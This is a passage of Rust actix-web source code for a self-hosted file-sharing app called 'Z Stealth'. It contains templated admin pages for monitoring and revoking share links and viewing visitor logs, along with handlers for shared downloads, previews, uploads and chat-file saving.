        .navbar-logo{{width:32px;height:32px;padding:6px}}
        .navbar-title{{font-size:1.125rem}}
        .navbar-links{{gap:0.25rem}}
        .navbar-link{{padding:0.3rem 0.5rem;font-size:0.8rem}}
    .control-card {{
      background: var(--card-background);
      border: 1px solid var(--border-color);
      border-radius: 1rem;
      padding: 1.5rem;
      margin-bottom: 2rem;
      display: flex;
      justify-content: space-between;
      align-items: center;
      box-shadow: var(--shadow-md);
      transition: all 0.3s ease;
    }}
    .control-card:hover {{
      box-shadow: var(--shadow-lg);
      border-color: var(--primary-light);
    }}
    .control-info h3 {{
      font-size: 1.1rem;
      margin-bottom: 0.25rem;
      color: var(--text-primary);
    }}
    .control-info p {{
      font-size: 0.9rem;
      color: var(--text-secondary);
    }}
    .control-toggle {{
      display: flex;
      align-items: center;
      gap: 1rem;
    }}
    .switch {{
      position: relative;
      display: inline-block;
      width: 50px;
      height: 26px;
    }}
    .switch input {{
      opacity: 0;
      width: 0;
      height: 0;
    }}
    .slider {{
      position: absolute;
      cursor: pointer;
      top: 0;
      left: 0;
      right: 0;
      bottom: 0;
      background-color: #374151;
      transition: .4s;
    }}
    .slider:before {{
      position: absolute;
      content: "";
      height: 18px;
      width: 18px;
      left: 4px;
      bottom: 4px;
      background-color: white;
      transition: .4s;
    }}
    input:checked + .slider {{
      background-color: var(--primary-color);
    }}
    input:focus + .slider {{
      box-shadow: 0 0 1px var(--primary-color);
    }}
    input:checked + .slider:before {{
      transform: translateX(24px);
    }}
    .slider.round {{
      border-radius: 34px;
    }}
    .slider.round:before {{
      border-radius: 50%;
    }}
    .status-text {{
      font-weight: 600;
      font-size: 0.95rem;
    }}
    .status-text.enabled {{
      color: var(--success-color);
    }}
    .status-text.disabled {{
      color: var(--error-color);
    }}
  </style>
</head>
<body>
<nav class="navbar">
  <a href="/?p=/" class="navbar-brand">
    <svg class="navbar-logo" viewBox="0 0 24 24">
      <path fill="currentColor" d="M12,11.5A2.5,2.5 0 0,1 9.5,9A2.5,2.5 0 0,1 12,6.5A2.5,2.5 0 0,1 14.5,9A2.5,2.5 0 0,1 12,11.5M12,2A10,10 0 0,0 2,12A10,10 0 0,0 12,22A10,10 0 0,0 22,12A10,10 0 0,0 12,2M12,4A8,8 0 0,1 20,12A8,8 0 0,1 12,20A8,8 0 0,1 4,12A8,8 0 0,1 12,4Z"/>
    </svg>
    <span class="navbar-title">Z Stealth</span>
  </a>
  <div class="nav-controls">
    <button id="navBack" class="nav-btn" title="Go Back">
      <svg viewBox="0 0 24 24" style="width:18px;height:18px;"><path fill="currentColor" d="M15.41,16.58L10.83,12L15.41,7.41L14,6L8,12L14,18L15.41,16.58Z"/></svg>
    </button>
    <button id="navForward" class="nav-btn" title="Go Forward">
      <svg viewBox="0 0 24 24" style="width:18px;height:18px;"><path fill="currentColor" d="M8.59,16.58L13.17,12L8.59,7.41L10,6L16,12L10,18L8.59,16.58Z"/></svg>
    </button>
    <a href="/?p=/" class="nav-btn" title="Home Folder">
      <svg viewBox="0 0 24 24" style="width:18px;height:18px;"><path fill="currentColor" d="M10,20V14H14V20H19V12H22L12,3L2,12H5V20H10Z"/></svg>
    </a>
  </div>
  <div class="navbar-links">
    <a href="/call/new" class="navbar-link" target="_blank" title="Start a secure audio/video call"><i class="fas fa-phone"></i> New Call</a>
    <a href="/chat/viewer" class="navbar-link" title="Secure Encrypted Chat"><i class="fas fa-comment-dots"></i> Secure Chat</a>
    <a href="/?p=/" class="navbar-link">Files</a>
    <a href="/admin/shares" class="navbar-link active">Shares</a>
    <a href="/admin/settings" class="navbar-link">Settings</a>
    <button onclick="logout()" class="navbar-link btn-logout">Logout</button>
  </div>
</nav>
<div class="page">
  <div class="page-header">
    <h1 class="page-title">🔗 Share Monitor</h1>
    <p class="page-sub">Manage all active share links — revoke, inspect visitors, copy links.</p>
  </div>
  <div class="stats-row">
    <div class="stat-chip"><div class="num">{total}</div><div class="lbl">Total Links</div></div>
    <div class="stat-chip"><div class="num">{active}</div><div class="lbl">Active</div></div>
    <div class="stat-chip"><div class="num">{total_visitors}</div><div class="lbl">Total Visitors</div></div>
  </div>
  {empty_or_grid}
</div>
<script>
  function revokeShare(token) {{
    if (!confirm('Revoke this share link? It will stop working immediately.')) return;
    const card = document.getElementById('card-' + token);
    if (card) {{
      card.style.transition = 'all 0.4s cubic-bezier(0.4, 0, 0.2, 1)';
      card.style.opacity = '0';
      card.style.transform = 'translateY(20px) scale(0.95)';
      card.style.maxHeight = '0px';
      card.style.padding = '0px';
      card.style.margin = '0px';
      card.style.borderWidth = '0px';
      setTimeout(() => {{
        card.remove();
        const grid = document.querySelector('.grid');
        if (grid && grid.children.length === 0) {{
          const container = grid.parentElement;
          grid.remove();
          const empty = document.createElement('div');
          empty.className = 'empty-state';
          empty.innerHTML = '<div class="empty-icon">🔗</div><p>No active share links</p><p class="empty-sub">Use the ⋮ menu on any file or folder to generate a share link.</p>';
          container.appendChild(empty);
        }}
      }}, 400);
    }}
    fetch('/admin/share/' + token, {{method:'DELETE',credentials:'same-origin'}})
      .then(r => {{
        if (r.ok) {{
          showToast('Share revoked ✓');
          const chips = document.querySelectorAll('.stat-chip .num');
          if (chips.length >= 2) {{
            let total = parseInt(chips[0].textContent) || 0;
            let active = parseInt(chips[1].textContent) || 0;
            if (total > 0) chips[0].textContent = total - 1;
            if (active > 0) chips[1].textContent = active - 1;
          }}
        }} else {{
          showToast('Failed to revoke', true);
          setTimeout(() => location.reload(), 1000);
        }}
      }}).catch(() => {{
        showToast('Error revoking', true);
        setTimeout(() => location.reload(), 1000);
      }});
  }}
  function copyLink(path) {{
    const url = window.location.origin + path;
    if (navigator.clipboard) {{
      navigator.clipboard.writeText(url).then(() => showToast('Copied! ' + url));
    }} else {{
      const i = document.createElement('input');
      i.value = url; document.body.appendChild(i); i.select();
      document.execCommand('copy'); document.body.removeChild(i);
      showToast('Copied!');
    }}
  }}
  function showToast(msg, err) {{
    const t = document.createElement('div');
    t.className = 'toast';
    t.textContent = msg;
    if (err) t.style.borderLeftColor = '#ef4444';
    document.body.appendChild(t);
    setTimeout(() => {{ t.classList.add('hide'); setTimeout(() => t.remove(), 300); }}, 2500);
  }}
  // Live countdown timers
  function updateCountdowns() {{
    document.querySelectorAll('.countdown[data-expires]').forEach(el => {{
      const exp = new Date(el.dataset.expires);
      const diff = Math.floor((exp - Date.now()) / 1000);
      if (diff <= 0) {{ el.textContent = 'Expired'; el.classList.add('critical'); return; }}
      const h = Math.floor(diff / 3600);
      const m = Math.floor((diff % 3600) / 60);
      const s = diff % 60;
      el.textContent = h > 0 ? `${{h}}h ${{m}}m` : m > 0 ? `${{m}}m ${{s}}s` : `${{s}}s`;
      if (diff < 300) el.classList.add('critical');
    }});
  }}
  updateCountdowns();
  setInterval(updateCountdowns, 1000);

  window.logout = function() {{
    document.cookie = "ztl_session=; expires=Thu, 01 Jan 1970 00:00:00 UTC; path=/;";
    window.location.href = "/login";
  }};

  document.addEventListener('DOMContentLoaded', function() {{
    var navBack = document.getElementById('navBack');
    var navForward = document.getElementById('navForward');
    if (navBack) {{
      navBack.addEventListener('click', function() {{
        window.history.back();
      }});
    }}
    if (navForward) {{
      navForward.addEventListener('click', function() {{
        window.history.forward();
      }});
    }}
  }});
</script>
</body>
</html>"#,
        total = shares.len(),
        active = shares.iter().filter(|(s, _)| Utc::now() <= s.expires_at).count(),
        total_visitors = shares.iter().map(|(_, v)| v).sum::<usize>(),
        empty_or_grid = if shares.is_empty() {
            empty_state.to_string()
        } else {
            format!("<div class=\"grid\">{}</div>", cards)
        },
    )
}

async fn render_share_detail_page(share: &ShareLink) -> String {
    let visitors = share.visitors.read().await;
    let mut rows = String::new();

    for visitor in visitors.values() {
        rows.push_str(&format!(
            r#"<tr>
                <td><code>{}</code></td>
                <td style="max-width:300px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="{}">{}</td>
                <td>{}</td>
                <td>{}</td>
                <td>{}</td>
            </tr>"#,
            html_escape(&visitor.ip),
            html_escape(&visitor.user_agent),
            html_escape(&visitor.user_agent),
            visitor.visits,
            visitor.first_seen.format("%Y-%m-%d %H:%M:%S UTC"),
            visitor.last_seen.format("%Y-%m-%d %H:%M:%S UTC")
        ));
    }

    format!(
        r#"<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width,initial-scale=1">
    <title>Share Access Details — Z Stealth</title>
    <link href="https://fonts.googleapis.com/css2?family=Plus+Jakarta+Sans:wght@400;500;600;700&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <style>
        :root {{
          --primary-color: #6D28D9;
          --primary-dark: #5B21B6;
          --primary-light: #7C3AED;
          --secondary-color: #7C3AED;
          --background-color: #0A0B1A;
          --card-background: #1A1B2B;
          --text-primary: #FFFFFF;
          --text-secondary: #94A3B8;
          --border-color: #2D2E3D;
          --hover-color: #5B21B6;
          --success-color: #22c55e;
          --error-color: #EF4444;
          --warning-color: #f59e0b;
          --glass-bg: rgba(26, 27, 43, 0.7);
          --glass-border: rgba(255, 255, 255, 0.08);
          --shadow-sm: 0 1px 2px 0 rgba(0, 0, 0, 0.35);
          --shadow-md: 0 6px 12px -2px rgba(0, 0, 0, 0.45);
          --shadow-lg: 0 22px 35px -8px rgba(0, 0, 0, 0.55);
          --shadow-xl: 0 30px 50px -12px rgba(0, 0, 0, 0.65);
        }}
        * {{margin:0;padding:0;box-sizing:border-box}}
        body {{font-family:'Plus Jakarta Sans',system-ui,sans-serif;background:var(--background-color);color:var(--text-primary);min-height:100vh}}
        
        /* Enhanced Navigation Bar */
        .navbar {{
            display: flex;
            justify-content: space-between;
            align-items: center;
            padding: 1.25rem 2rem;
            background: var(--glass-bg);
            border-bottom: 1px solid var(--glass-border);
            box-shadow: var(--shadow-lg);
            position: sticky;
            top: 0;
            z-index: 100;
            backdrop-filter: blur(10px);
            -webkit-backdrop-filter: blur(10px);
            transition: all 0.3s ease;
        }}
        .navbar:hover {{
            box-shadow: var(--shadow-xl);
            background: var(--card-background);
        }}
        .nav-controls {{
            display: flex;
            align-items: center;
            gap: 0.5rem;
            background: rgba(0, 0, 0, 0.25);
            padding: 0.25rem 0.5rem;
            border-radius: 0.75rem;
            border: 1px solid var(--border-color);
        }}
        .nav-btn {{
            background: transparent;
            border: none;
            color: var(--text-secondary);
            font-size: 0.95rem;
            cursor: pointer;
            padding: 0.4rem 0.6rem;
            border-radius: 0.5rem;
            display: flex;
            align-items: center;
            justify-content: center;
            transition: all 0.2s ease;
            text-decoration: none;
        }}
        .nav-btn:hover {{
            color: var(--text-primary);
            background: rgba(255, 255, 255, 0.08);
        }}
        .navbar-brand {{
            display: flex;
            align-items: center;
            gap: 1.25rem;
            text-decoration: none;
            color: var(--text-primary);
            transition: all 0.3s ease;
        }}
        .navbar-brand:hover {{
            transform: translateX(3px);
        }}
        .navbar-logo {{
            height: 40px;
            width: 40px;
            border-radius: 12px;
            background: var(--background-color);
            padding: 8px;
            box-shadow: var(--shadow-md);
            transition: all 0.3s ease;
            color: var(--primary-color);
        }}
        .navbar-brand:hover .navbar-logo {{
            transform: rotate(5deg) scale(1.1);
            box-shadow: var(--shadow-lg);
        }}
        .navbar-title {{
            font-size: 1.5rem;
            font-weight: 700;
            letter-spacing: -0.02em;
            background: linear-gradient(135deg, var(--primary-color), var(--secondary-color));
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
        }}
        .navbar-links {{
            display: flex;
            gap: 1.75rem;
            align-items: center;
        }}
        .navbar-link {{
            color: var(--text-secondary);
            text-decoration: none;
            font-weight: 500;
            font-size: 1rem;
            transition: all 0.3s ease;
            padding: 0.75rem 1rem;
            border-radius: 0.75rem;
            position: relative;
        }}
        .navbar-link:hover {{
            color: var(--primary-color);
            background: rgba(109, 40, 217, 0.14);
            transform: translateY(-2px);
        }}
        .navbar-link.active {{
            color: var(--primary-color);
            font-weight: 600;
            background: rgba(109, 40, 217, 0.2);
        }}
        .navbar-link.active::after {{
            content: '';
            position: absolute;
            bottom: -2px;
            left: 1rem;
            right: 1rem;
            height: 2px;
            background: linear-gradient(90deg, var(--primary-color), var(--secondary-color));
            border-radius: 2px;
            animation: slideIn 0.3s ease;
        }}
        @keyframes slideIn {{
            from {{ transform: scaleX(0); }}
            to {{ transform: scaleX(1); }}
        }}

        .page {{ max-width: 1280px; margin: 0 auto; padding: 2rem; position: relative; z-index: 1; }}
        .page-header {{ margin-bottom: 2rem; }}
        .page-title {{ font-size: 2rem; font-weight: 700; margin-bottom: .25rem; }}
        .page-sub {{ color: var(--text-secondary); }}
        .back-link-btn {{ display: inline-flex; align-items: center; gap: 0.35rem; margin-bottom: 1rem; color: var(--primary-light); text-decoration: none; font-size: 0.9rem; font-weight: 500; transition: all 0.2s; }}
        .back-link-btn:hover {{ color: var(--text-primary); transform: translateX(-3px); }}
        
        .meta-card {{
            background: var(--card-background);
            border: 1px solid var(--border-color);
            border-radius: 1.125rem;
            padding: 1.5rem;
            margin-bottom: 2rem;
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(220px, 1fr));
            gap: 1.25rem;
        }}
        .meta-item {{
            display: flex;
            flex-direction: column;
            gap: 0.25rem;
        }}
        .meta-lbl {{
            font-size: 0.8rem;
            color: var(--text-secondary);
            text-transform: uppercase;
            letter-spacing: 0.05em;
        }}
        .meta-val {{
            font-size: 1rem;
            font-weight: 600;
            color: var(--text-primary);
        }}
        .meta-val code {{
            color: #fcd34d;
            background: rgba(0, 0, 0, 0.25);
            padding: 0.15rem 0.35rem;
            border-radius: 0.25rem;
            font-size: 0.9rem;
        }}
        
        .table-container {{
            background: var(--card-background);
            border: 1px solid var(--border-color);
            border-radius: 1.125rem;
            overflow: hidden;
            margin-top: 1.5rem;
            box-shadow: var(--shadow-lg);
        }}
        table {{ width: 100%; border-collapse: collapse; text-align: left; }}
        th, td {{ padding: 1rem 1.25rem; border-bottom: 1px solid var(--border-color); }}
        th {{
            background: rgba(255, 255, 255, 0.02);
            color: var(--text-primary);
            font-weight: 600;
            font-size: 0.85rem;
            text-transform: uppercase;
            letter-spacing: 0.05em;
        }}
        tr:last-child td {{ border-bottom: none; }}
        tr:hover td {{ background: rgba(109, 40, 217, 0.03); }}
        td {{ color: var(--text-secondary); font-size: 0.9rem; }}
        td code {{
            color: #fcd34d;
            background: rgba(0, 0, 0, 0.25);
            padding: 0.2rem 0.4rem;
            border-radius: 0.25rem;
        }}
        .empty-state {{ text-align: center; padding: 4rem 2rem; color: var(--text-secondary); }}
        
        @keyframes twinkle{{0%,100%{{opacity:.2;transform:scale(.8)}}50%{{opacity:1;transform:scale(1.1)}}}}
        body::before{{content:'';position:fixed;inset:0;background-image:radial-gradient(1px 1px at 10% 20%,rgba(255,255,255,.8) 50%,transparent 50%),radial-gradient(2px 2px at 30% 80%,rgba(255,255,255,.6) 50%,transparent 50%),radial-gradient(1.5px 1.5px at 80% 30%,rgba(255,255,255,.7) 50%,transparent 50%);background-repeat:repeat;animation:twinkle 4s infinite;opacity:.2;z-index:0;pointer-events:none}}
        .btn-logout{{background:transparent;border:none;cursor:pointer;font-family:inherit}}
        @media (max-width: 768px) {{
            .page{{padding:1rem}}
            .navbar{{padding:0.75rem 1rem;flex-wrap:wrap;gap:0.75rem;justify-content:space-between}}
            .navbar-brand{{order:1}}
            .navbar-links{{order:2;gap:0.5rem}}
            .navbar-link{{padding:0.4rem 0.6rem;font-size:0.875rem}}
            .nav-controls{{order:3;width:100%;justify-content:center;margin-top:0.25rem}}
            .navbar-title{{font-size:1.25rem}}
            .page-header{{margin-bottom:1.5rem}}
            .page-title{{font-size:1.75rem}}
        }}
        @media (max-width: 480px) {{
            .page{{padding:0.75rem}}
            .navbar{{padding:0.5rem 0.75rem;gap:0.5rem}}
            .navbar-logo{{width:32px;height:32px;padding:6px}}
            .navbar-title{{font-size:1.125rem}}
            .navbar-links{{gap:0.25rem}}
            .navbar-link{{padding:0.3rem 0.5rem;font-size:0.8rem}}
        }}
    </style>
</head>
<body>
<nav class="navbar">
  <a href="/?p=/" class="navbar-brand">
    <svg class="navbar-logo" viewBox="0 0 24 24">
      <path fill="currentColor" d="M12,11.5A2.5,2.5 0 0,1 9.5,9A2.5,2.5 0 0,1 12,6.5A2.5,2.5 0 0,1 14.5,9A2.5,2.5 0 0,1 12,11.5M12,2A10,10 0 0,0 2,12A10,10 0 0,0 12,22A10,10 0 0,0 22,12A10,10 0 0,0 12,2M12,4A8,8 0 0,1 20,12A8,8 0 0,1 12,20A8,8 0 0,1 4,12A8,8 0 0,1 12,4Z"/>
    </svg>
    <span class="navbar-title">Z Stealth</span>
  </a>
  <div class="nav-controls">
    <button id="navBack" class="nav-btn" title="Go Back">
      <svg viewBox="0 0 24 24" style="width:18px;height:18px;"><path fill="currentColor" d="M15.41,16.58L10.83,12L15.41,7.41L14,6L8,12L14,18L15.41,16.58Z"/></svg>
    </button>
    <button id="navForward" class="nav-btn" title="Go Forward">
      <svg viewBox="0 0 24 24" style="width:18px;height:18px;"><path fill="currentColor" d="M8.59,16.58L13.17,12L8.59,7.41L10,6L16,12L10,18L8.59,16.58Z"/></svg>
    </button>
    <a href="/?p=/" class="nav-btn" title="Home Folder">
      <svg viewBox="0 0 24 24" style="width:18px;height:18px;"><path fill="currentColor" d="M10,20V14H14V20H19V12H22L12,3L2,12H5V20H10Z"/></svg>
    </a>
  </div>
  <div class="navbar-links">
    <a href="/call/new" class="navbar-link" target="_blank" title="Start a secure audio/video call"><i class="fas fa-phone"></i> New Call</a>
    <a href="/chat/viewer" class="navbar-link" title="Secure Encrypted Chat"><i class="fas fa-comment-dots"></i> Secure Chat</a>
    <a href="/?p=/" class="navbar-link">Files</a>
    <a href="/admin/shares" class="navbar-link active">Shares</a>
    <a href="/admin/settings" class="navbar-link">Settings</a>
    <button onclick="logout()" class="navbar-link btn-logout">Logout</button>
  </div>
</nav>
<div class="page">
    <a href="/admin/shares" class="back-link-btn">
        <svg viewBox="0 0 24 24" style="width:16px;height:16px;vertical-align:middle;fill:currentColor;"><path d="M20,11H7.83l5.59-5.59L12,4l-8,8l8,8l1.41-1.41L7.83,13H20V11Z"/></svg> Back to Share Monitor
    </a>
    
    <div class="page-header">
        <h1 class="page-title">👁 Visitor Log</h1>
        <p class="page-sub">Access history and stats for this secure share link.</p>
    </div>

    <div class="meta-card">
        <div class="meta-item">
            <span class="meta-lbl">Token</span>
            <span class="meta-val"><code>{}</code></span>
        </div>
        <div class="meta-item">
            <span class="meta-lbl">Resource Path</span>
            <span class="meta-val" title="{}">{}</span>
        </div>
        <div class="meta-item">
            <span class="meta-lbl">Expiration</span>
            <span class="meta-val">{}</span>
        </div>
        <div class="meta-item">
            <span class="meta-lbl">Visitor Limit</span>
            <span class="meta-val">{} people</span>
        </div>
    </div>

    <div class="table-container">
        <table>
            <thead>
                <tr>
                    <th>IP Address</th>
                    <th>User Agent</th>
                    <th>Visits</th>
                    <th>First Seen</th>
                    <th>Last Seen</th>
                </tr>
            </thead>
            <tbody>
                {}
                {}
            </tbody>
        </table>
    </div>
</div>

<script>
  window.logout = function() {{
    document.cookie = "ztl_session=; expires=Thu, 01 Jan 1970 00:00:00 UTC; path=/;";
    window.location.href = "/login";
  }};

  document.addEventListener('DOMContentLoaded', function() {{
    var navBack = document.getElementById('navBack');
    var navForward = document.getElementById('navForward');
    if (navBack) {{
      navBack.addEventListener('click', function() {{
        window.history.back();
      }});
    }}
    if (navForward) {{
      navForward.addEventListener('click', function() {{
        window.history.forward();
      }});
    }}
  }});
</script>
</body>
</html>"#,
        html_escape(&share.token),
        html_escape(&share.root_path.display().to_string()),
        html_escape(&share.root_path.display().to_string()),
        format_expiry(&share.expires_at),
        share.max_people,
        if rows.is_empty() { "<tr><td colspan=\"5\" style=\"text-align:center;padding:3rem;color:var(--text-secondary);\">No visitors yet</td></tr>" } else { "" },
        rows
    )
}

#[post("/admin/share")]
pub async fn create_share_link(
    req: HttpRequest,
    form: web::Json<CreateShareRequest>,
    share_state: web::Data<ShareState>,
) -> impl Responder {
    if !is_authenticated(&req).await {
        return HttpResponse::Unauthorized().body("Login required");
    }

    let root_path = PathBuf::from(&form.path);
    if !root_path.exists() {
        return HttpResponse::BadRequest().body("Path does not exist");
    }

    let Some(mode) = ShareMode::from_str(&form.mode) else {
        return HttpResponse::BadRequest().body("Invalid share mode");
    };

    let minutes = form.minutes.unwrap_or(60).clamp(1, 24 * 60);
    let max_people = form.max_people.unwrap_or(2).clamp(1, 100);
    let token = share_state
        .create_share_with_limit(root_path, mode, Duration::from_secs(minutes * 60), max_people)
        .await;
    let url_path = format!("/s/{}", token);
    let admin_url = format!("/admin/share/{}", token);
    let expires_at = format_expiry(&(Utc::now() + chrono::Duration::minutes(minutes as i64)));

    HttpResponse::Ok().json(CreateShareResponse {
        url_path,
        token,
        mode,
        minutes,
        max_people,
        expires_at,
        admin_url,
    })
}

#[get("/s/{token}")]
pub async fn shared_index(
    token: web::Path<String>,
    query: web::Query<HashMap<String, String>>,
    share_state: web::Data<ShareState>,
    req: HttpRequest,
) -> Result<HttpResponse, Error> {
    if !crate::file_operations::file_server::FILESYSTEM_ENABLED.load(std::sync::atomic::Ordering::Relaxed) {
        return Ok(HttpResponse::Forbidden().body("File sharing is temporarily disabled"));
    }
    let token = token.into_inner();
    let Some(share) = share_state.get_share(&token).await else {
        return Ok(HttpResponse::NotFound().body("Invalid or expired share link"));
    };
    if let Err(response) = enforce_share_limit(&share, &req).await {
        return Ok(response);
    }

    let relative_path = query.get("p").map(String::as_str).unwrap_or("");
    let Some(path) = resolve_shared_path(&share.root_path, relative_path) else {
        return Ok(HttpResponse::NotFound().body("Path not found"));
    };

    if path.is_dir() {
        return Ok(HttpResponse::Ok()
            .content_type("text/html; charset=utf-8")
            .body(render_shared_listing(
                &token,
                &share,
                &path,
                relative_path,
                share.visitors.read().await.len(),
            )));
    }

    let file_name = path.file_name().and_then(|name| name.to_str()).unwrap_or("file");
    Ok(HttpResponse::Ok()
        .content_type("text/html; charset=utf-8")
        .body(render_shared_file_page(&token, &share, relative_path, file_name)))
}

#[get("/s/{token}/download")]
pub async fn shared_download(
    token: web::Path<String>,
    query: web::Query<HashMap<String, String>>,
    share_state: web::Data<ShareState>,
    req: HttpRequest,
) -> Result<HttpResponse, Error> {
    if !crate::file_operations::file_server::FILESYSTEM_ENABLED.load(std::sync::atomic::Ordering::Relaxed) {
        return Ok(HttpResponse::Forbidden().body("File sharing is temporarily disabled"));
    }
    let token = token.into_inner();
    let Some(share) = share_state.get_share(&token).await else {
        return Ok(HttpResponse::NotFound().body("Invalid or expired share link"));
    };
    if let Err(response) = enforce_share_limit(&share, &req).await {
        return Ok(response);
    }

    if !share.mode.can_download() {
        return Ok(HttpResponse::Forbidden().body("Download not allowed for this share"));
    }

    let relative_path = query.get("p").map(String::as_str).unwrap_or("");
    let Some(path) = resolve_shared_path(&share.root_path, relative_path) else {
        return Ok(HttpResponse::NotFound().body("File not found"));
    };

    if !path.is_file() {
        return Ok(HttpResponse::BadRequest().body("Requested path is not a file"));
    }

    Ok(NamedFile::open(path)?.into_response(&req))
}

#[get("/s/{token}/raw")]
pub async fn shared_raw(
    token: web::Path<String>,
    query: web::Query<HashMap<String, String>>,
    share_state: web::Data<ShareState>,
    req: HttpRequest,
) -> Result<HttpResponse, Error> {
    if !crate::file_operations::file_server::FILESYSTEM_ENABLED.load(std::sync::atomic::Ordering::Relaxed) {
        return Ok(HttpResponse::Forbidden().body("File sharing is temporarily disabled"));
    }
    let token = token.into_inner();
    let Some(share) = share_state.get_share(&token).await else {
        return Ok(HttpResponse::NotFound().body("Invalid or expired share link"));
    };
    if let Err(response) = enforce_share_limit(&share, &req).await {
        return Ok(response);
    }

    let relative_path = query.get("p").map(String::as_str).unwrap_or("");
    let Some(path) = resolve_shared_path(&share.root_path, relative_path) else {
        return Ok(HttpResponse::NotFound().body("File not found"));
    };

    if !path.is_file() {
        return Ok(HttpResponse::BadRequest().body("Requested path is not a file"));
    }

    // Serve inline so PDFs, images, etc. render in the browser
    let file = NamedFile::open(&path)?;
    let file_name = path.file_name().and_then(|n| n.to_str()).unwrap_or("file");
    Ok(file
        .set_content_disposition(actix_web::http::header::ContentDisposition {
            disposition: actix_web::http::header::DispositionType::Inline,
            parameters: vec![
                actix_web::http::header::DispositionParam::Filename(file_name.to_string()),
            ],
        })
        .into_response(&req))
}

#[get("/s/{token}/preview")]
pub async fn shared_preview(
    token: web::Path<String>,
    query: web::Query<HashMap<String, String>>,
    share_state: web::Data<ShareState>,
    req: HttpRequest,
) -> Result<HttpResponse, Error> {
    if !crate::file_operations::file_server::FILESYSTEM_ENABLED.load(std::sync::atomic::Ordering::Relaxed) {
        return Ok(HttpResponse::Forbidden().body("File sharing is temporarily disabled"));
    }
    let token = token.into_inner();
    let Some(share) = share_state.get_share(&token).await else {
        return Ok(HttpResponse::NotFound().body("Invalid or expired share link"));
    };
    if let Err(response) = enforce_share_limit(&share, &req).await {
        return Ok(response);
    }

    let relative_path = query.get("p").map(String::as_str).unwrap_or("");
    let Some(path) = resolve_shared_path(&share.root_path, relative_path) else {
        return Ok(HttpResponse::NotFound().body("File not found"));
    };

    if !path.is_file() {
        return Ok(HttpResponse::BadRequest().body("Requested path is not a file"));
    }

    let file_name = path.file_name().and_then(|name| name.to_str()).unwrap_or("file");
    Ok(HttpResponse::Ok()
        .content_type("text/html; charset=utf-8")
        .body(render_shared_file_page(&token, &share, relative_path, file_name)))
}

#[post("/s/{token}/upload")]
pub async fn shared_upload(
    token: web::Path<String>,
    query: web::Query<HashMap<String, String>>,
    share_state: web::Data<ShareState>,
    req: HttpRequest,
    mut payload: Multipart,
) -> Result<HttpResponse, Error> {
    if !crate::file_operations::file_server::FILESYSTEM_ENABLED.load(std::sync::atomic::Ordering::Relaxed) {
        return Ok(HttpResponse::Forbidden().body("File sharing is temporarily disabled"));
    }
    let token = token.into_inner();
    let Some(share) = share_state.get_share(&token).await else {
        return Ok(HttpResponse::NotFound().body("Invalid or expired share link"));
    };
    if let Err(response) = enforce_share_limit(&share, &req).await {
        return Ok(response);
    }

    if !share.mode.can_upload() {
        return Ok(HttpResponse::Forbidden().body("Upload not allowed for this share"));
    }

    let relative_path = query.get("p").map(String::as_str).unwrap_or("");
    let Some(upload_dir) = resolve_upload_dir(&share.root_path, relative_path) else {
        return Ok(HttpResponse::NotFound().body("Upload directory not found"));
    };

    tokio::fs::create_dir_all(&upload_dir).await?;

    while let Some(item) = payload.next().await {
        let mut field = item?;
        let Some(filename) = field.content_disposition().get_filename() else {
            continue;
        };

        let filepath = upload_dir.join(sanitize_filename::sanitize(filename));
        let mut file = tokio::fs::File::create(filepath).await?;

        while let Some(chunk) = field.next().await {
            file.write_all(&chunk?).await?;
        }
    }

    Ok(HttpResponse::SeeOther()
        .append_header((
            "Location",
            format!("/s/{}?p={}", token, urlencoding::encode(relative_path)),
        ))
        .finish())
}

#[get("/admin/shares")]
pub async fn admin_share_monitor(
    req: HttpRequest,
    share_state: web::Data<ShareState>,
) -> impl Responder {
    if !is_authenticated(&req).await {
        return HttpResponse::Found()
            .append_header(("Location", "/login"))
            .finish();
    }

    let shares = share_state.list_shares().await;
    let mut data = Vec::new();
    for share in shares {
        let visitor_count = share.visitors.read().await.len();
        data.push((share, visitor_count));
    }

    HttpResponse::Ok()
        .content_type("text/html; charset=utf-8")
        .body(render_admin_shares_page(&data))
}

#[get("/admin/share/{token}")]
pub async fn admin_share_detail(
    req: HttpRequest,
    token: web::Path<String>,
    share_state: web::Data<ShareState>,
) -> impl Responder {
    if !is_authenticated(&req).await {
        return HttpResponse::Found()
            .append_header(("Location", "/login"))
            .finish();
    }

    let token = token.into_inner();
    let Some(share) = share_state.get_share(&token).await else {
        return HttpResponse::NotFound().body("Share not found");
    };

    HttpResponse::Ok()
        .content_type("text/html; charset=utf-8")
        .body(render_share_detail_page(&share).await)
}

/// Revoke a share link (DELETE /admin/share/{token})
#[delete("/admin/share/{token}")]
pub async fn revoke_share_link(
    req: HttpRequest,
    token: web::Path<String>,
    share_state: web::Data<ShareState>,
) -> impl Responder {
    if !is_authenticated(&req).await {
        return HttpResponse::Unauthorized().body("Login required");
    }
    let token = token.into_inner();
    if share_state.revoke_share(&token).await {
        HttpResponse::Ok().body("revoked")
    } else {
        HttpResponse::NotFound().body("Share not found")
    }
}

/// Return the current public tunnel URL (GET /api/tunnel-url)
#[get("/api/tunnel-url")]
pub async fn get_tunnel_url_handler(req: HttpRequest) -> impl Responder {
    if !is_authenticated(&req).await {
        return HttpResponse::Unauthorized().body("Login required");
    }
    let url = get_tunnel_url().await;
    HttpResponse::Ok()
        .content_type("application/json")
        .body(format!(r#"{{"url":"{}"}}"#, url))
}

#[post("/api/chat/save")]
pub async fn save_chat_api(
    req: HttpRequest,
    body: web::Bytes,
    query: web::Query<HashMap<String, String>>,
) -> impl Responder {
    if !is_authenticated(&req).await {
        return HttpResponse::Unauthorized().body("Unauthorized");
    }
    let Some(file_path) = query.get("p") else {
        return HttpResponse::BadRequest().body("Missing file path");
    };
    let path = Path::new(file_path);
    if !path.exists() || !path.is_file() {
        return HttpResponse::NotFound().body("File not found");
    }
    if path.extension().and_then(|e| e.to_str()).unwrap_or("").to_lowercase() != "chat" {
        return HttpResponse::BadRequest().body("Invalid file type: must be .chat");
    }
    
    match tokio::fs::write(path, body).await {
        Ok(_) => HttpResponse::Ok().body("Saved successfully"),
        Err(e) => HttpResponse::InternalServerError().body(format!("Failed to write file: {}", e)),
    }
}

#[post("/s/{token}/save")]
pub async fn shared_save_chat(
    token: web::Path<String>,
